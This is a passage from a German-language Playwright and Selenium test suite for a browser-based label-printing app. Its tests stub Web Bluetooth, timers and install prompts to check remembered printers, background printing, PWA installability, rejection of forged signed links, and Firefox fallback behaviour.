    Z = Zwei(b, 'window.__k=0;window.BroadcastChannel=class{constructor(){__k++}};', 'Mozilla/5.0 (Linux; Android 16) Chrome/149.0 Mobile'); q = Z.klick(link(pack(bild()))); assert q.evaluate('__k') == 0 and q.is_visible('#go')
@test('Druck im Hintergrund: gebremste Zeitgeber im verdeckten Tab halten den Druck nicht auf')
def t(b):
    Z = Zwei(b, "if(!location.hash)0;window.__brems=()=>{Object.defineProperty(document,'hidden',{get:()=>true});const s=setTimeout;window.setTimeout=(f,ms,...a)=>s(f,ms>1?Math.max(ms,20000):ms,...a)};"); B = [bild(), bild()]; q = Z.erste(B[0]); q.evaluate('__brems()'); Z.klick(link(pack(B[1])), 3000); assert seiten(q) == B and 'Fertig' in q.inner_text('#msg')
MERK = "const bt=navigator.bluetooth,frag=bt.requestDevice;window.__v=0;let da=null;bt.getDevices=async()=>window.__leer?[]:[await(async()=>{const d=await frag({});__p.asked=0;const c=d.gatt.connect;d.gatt.connect=async()=>{__v++;if(window.__fern)throw new Error('range');return c()};d.addEventListener=(t,f)=>{if(t==='advertisementreceived')da=f};d.watchAdvertisements=async()=>{if(!window.__stumm)setTimeout(()=>{window.__fern=0;da({})},50)};return d})()];"
@test('Chrome-Schalter: gemerkter Drucker druckt ohne Auswahl, sonst Knopf wie bisher, Fälschungen verbinden nie')
def t(b):
    x = bild()
    for zusatz in ('', 'window.__fern=1;'): Z = Zwei(b, MERK + zusatz); q = Z.klick(link(pack(x)), 2600); assert seiten(q) == [x] and not q.evaluate('__p.asked||0') and q.evaluate('__v') > 0, q.inner_text('#msg')
    y = bild(); assert Z.klick(link(pack(y))).is_closed() and seiten(q) == [x, y]
    Z = Zwei(b, MERK + 'window.__leer=1;'); q = Z.klick(link(pack(x))); assert q.is_visible('#go') and seiten(q) == []; q.click('#go'); q.wait_for_timeout(1300); assert seiten(q) == [x] and q.evaluate('__p.asked') == 1
    Z = Zwei(b, MERK + 'window.__fern=window.__stumm=1;'); q = Z.klick(link(pack(x)), 9500); assert seiten(q) == [] and 'antwortet nicht' in q.inner_text('#msg') and q.is_visible('#go')
    d = pack(x); q = Zwei(b, MERK).klick(link(d, sign(d, FREMD))); assert q.evaluate('__v') == 0 and seiten(q) == []
@test('Druck-App: installierbar, Aufruf web+etikett angemeldet, Installationsknopf nur dort')
def t(b):
    p = auf(b, app=True, js=MIT); c = p.context.new_cdp_session(p); m = c.send('Page.getAppManifest'); assert not m['errors'], m['errors']; j = json.loads(m['data']); assert j['protocol_handlers'] == [{'protocol': 'web+etikett', 'url': './#%s'}]; ph = m.get('manifest', {}).get('protocolHandlers'); assert ph is None or ph[0]['url'] == URL + 'druck/#%s', ph; f = [x['errorId'] for x in c.send('Page.getInstallabilityErrors')['installabilityErrors']]; assert set(f) <= {'in-incognito'}, f
    E = "dispatchEvent(Object.assign(new Event('beforeinstallprompt',{cancelable:true}),{prompt:async()=>{window.__inst=1}}))"; p.evaluate(E); p.click('#inst'); assert p.evaluate('__inst') == 1 and 'inst' not in sicht(p)
    p = auf(b, js=MIT); p.evaluate(E); assert 'inst' not in sicht(p); p = auf(b, app=True, js=MIT, ua=ANDROID); p.evaluate(E); assert 'inst' not in sicht(p)
@test('Echter Firefox: Seite bleibt stehen, auch wenn die Druck-App fehlt, Link liegt in der Zwischenablage')
def t(b):
    if not os.environ.get('FIREFOX'): print('       übersprungen: FIREFOX und GECKO (geckodriver) nicht gesetzt'); return
    from selenium import webdriver; from selenium.webdriver.common.by import By; from selenium.webdriver.common.keys import Keys
    o = webdriver.FirefoxOptions(); o.binary_location = os.environ['FIREFOX']; o.add_argument('-headless'); f = webdriver.Firefox(options=o, service=webdriver.FirefoxService(os.environ['GECKO']))
    try:
        l = link(pack(bild())); f.get(URL + l); time.sleep(1); k = lambda: [x.get_attribute('id') for x in f.find_elements(By.TAG_NAME, 'button') if x.is_displayed()]; msg = lambda: f.find_element(By.ID, 'msg').text
        assert k() == ['chrome', 'copy', 'back'], (k(), msg()); f.find_element(By.ID, 'chrome').click(); time.sleep(1.5); assert f.current_url == URL and len(f.window_handles) == 1 and f.find_elements(By.TAG_NAME, 'canvas') and 'Passiert nichts' in msg(), (f.current_url, msg())
        if os.environ.get('BILD'): f.save_screenshot(os.environ['BILD'])
        (W / 'feld.html').write_text('<textarea></textarea>'); f.get(URL + 'feld.html'); q = f.find_element(By.TAG_NAME, 'textarea'); q.click(); q.send_keys(Keys.CONTROL, 'v'); time.sleep(.3); assert q.get_property('value') == URL + 'druck/' + l, q.get_property('value')[:80]
        f.get(URL + 'druck/' + l); time.sleep(1); assert k() == ['chrome', 'copy'], k(); print('       Firefox', f.capabilities['browserVersion'])
    finally: f.quit()
if __name__ == '__main__':
    with sync_playwright() as p:
        b = p.chromium.launch()
        for n, f in tests:
            try: f(b); r = 'OK    '
            except Exception as e: r = 'FEHLER'; n += '  → ' + str(e)[:300].replace('\n', ' ')
            res.append(r); print(r, n, flush=True)
        b.close()
    k = sum(r != 'OK    ' for r in res); print(f'\n{len(res) - k} von {len(res)} bestanden'); sys.exit(bool(k))
